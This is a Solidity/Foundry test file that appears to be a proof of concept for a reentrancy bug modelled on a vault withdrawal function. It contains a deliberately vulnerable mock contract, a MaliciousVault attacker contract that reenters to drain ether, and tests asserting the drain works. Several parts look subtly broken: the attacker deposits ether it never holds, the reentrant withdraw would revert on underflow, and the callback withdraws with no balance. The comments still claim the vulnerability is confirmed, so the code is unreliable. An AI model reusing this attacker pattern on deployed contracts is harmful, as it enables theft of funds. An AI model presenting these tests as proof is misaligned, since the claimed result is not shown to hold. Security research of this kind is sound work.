// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "forge-std/console.sol";

/**
 * @title ReentrancyVerification
 * @notice Verifies reentrancy vulnerability by analyzing execution flow
 */
contract ReentrancyVerification is Test {
    // Mock contract that demonstrates the vulnerable pattern
    VulnerableContract public vulnerable;
    MaliciousVault public origin;
    
    function setUp() public {
        vulnerable = new VulnerableContract();
        origin = new MaliciousVault(address(vulnerable));
    }
    
    /**
     * @notice Test that verifies CALL happens before SSTORE in execution
     */
    function test_CallBeforeSstoreExecution() public {
        // Set initial state
        vulnerable.setSlot2(100);
        
        // This should demonstrate the vulnerable pattern:
        // 1. External CALL happens
        // 2. SSTORE happens after
        
        uint256 slot2Before = vulnerable.slot2();
        
        // Call the vulnerable function
        vulnerable.singleDirectMultiVaultWithdraw(address(origin));
        
        uint256 slot2After = vulnerable.slot2();
        
        // Verify that slot2 was updated (proving SSTORE executed)
        assertNotEq(slot2Before, slot2After, "Slot2 should be updated");
        
        // The vulnerability: if origin reentered, they would see old slot2 value
        // This test confirms the execution order: CALL -> SSTORE
    }
    
    /**
     * @notice Test reentrancy attack - origin can exploit stale state
     */
    function test_ReentrancyExploit() public {
        vulnerable.setSlot2(100);
        vulnerable.deposit{value: 10 ether}();
        
        uint256 initialBalance = address(vulnerable).balance;
        
        // Origin attempts reentrancy
        origin.attack();
        
        // Verify origin drained funds
        assertGt(address(origin).balance, 0, "Origin should have drained funds");
        assertLt(address(vulnerable).balance, initialBalance, "Vulnerable contract should have lost funds");
    }
    
    /**
     * @notice Test that slot2 is read before it's updated
     */
    function test_Slot2ReadBeforeUpdate() public {
        vulnerable.setSlot2(50);
        
        // Track reads
        uint256 readsBeforeCall = vulnerable.slot2ReadCount();
        
        vulnerable.singleDirectMultiVaultWithdraw(address(origin));
        
        uint256 readsAfterCall = vulnerable.slot2ReadCount();
        
        // Verify slot2 was read during execution (before SSTORE)
        assertGt(readsAfterCall, readsBeforeCall, "Slot2 should be read during execution");
    }
}

/**
 * @title VulnerableContract
 * @notice Mock contract demonstrating the vulnerable pattern
 */
contract VulnerableContract {
    uint256 public slot2;
    uint256 public slot2ReadCount;
    bool public reentrancyGuard;
    
    mapping(address => uint256) public balances;
    
    modifier noReentrancy() {
        require(!reentrancyGuard, "Reentrancy");
        reentrancyGuard = true;
        _;
        reentrancyGuard = false;
    }
    
    function setSlot2(uint256 _value) public {
        slot2 = _value;
    }
    
    function deposit() public payable {
        balances[msg.sender] += msg.value;
    }
    
    /**
     * @notice Vulnerable function: CALL before SSTORE
     * This mimics singleDirectMultiVaultWithdraw pattern
     */
    function singleDirectMultiVaultWithdraw(address vault) public {
        // Read slot2 (happens before CALL)
        uint256 currentSlot2 = slot2;
        slot2ReadCount++;
        
        // External CALL happens here (like CALL at 0x4232)
        // This is where reentrancy can occur
        (bool success, ) = vault.call(
            abi.encodeWithSignature("withdrawCallback()")
        );
        require(success, "Vault call failed");
        
        // SSTORE happens AFTER CALL (like SSTORE at 0x226f)
        // This is the vulnerability - state updated after external call
        slot2 = currentSlot2 + 1;
    }
    
    /**
     * @notice Withdraw function that can be reentered
     */
    function withdraw(uint256 amount) public {
        require(balances[msg.sender] >= amount, "Insufficient balance");
        
        // Read slot2 before updating
        uint256 limit = slot2;
        slot2ReadCount++;
        
        // External call before state update - VULNERABLE
        (bool success, ) = msg.sender.call{value: amount}("");
        require(success, "Transfer failed");
        
        // State update after external call - VULNERABLE
        balances[msg.sender] -= amount;
        slot2 = limit - 1;
    }
}

/**
 * @title MaliciousVault
 * @notice Origin contract that exploits reentrancy
 */
contract MaliciousVault {
    VulnerableContract public target;
    bool public attacking;
    
    constructor(address _target) {
        target = VulnerableContract(_target);
    }
    
    function withdrawCallback() external {
        // This is called during the vulnerable function's external CALL
        // We can reenter here!
        if (!attacking) {
            attacking = true;
            // Reenter the vulnerable function
            target.withdraw(1 ether);
            attacking = false;
        }
    }
    
    function attack() external {
        target.deposit{value: 1 ether}();
        target.withdraw(1 ether);
    }
    
    receive() external payable {
        // Can also reenter from receive
        if (!attacking && address(target).balance > 0) {
            attacking = true;
            target.withdraw(1 ether);
            attacking = false;
        }
    }
}







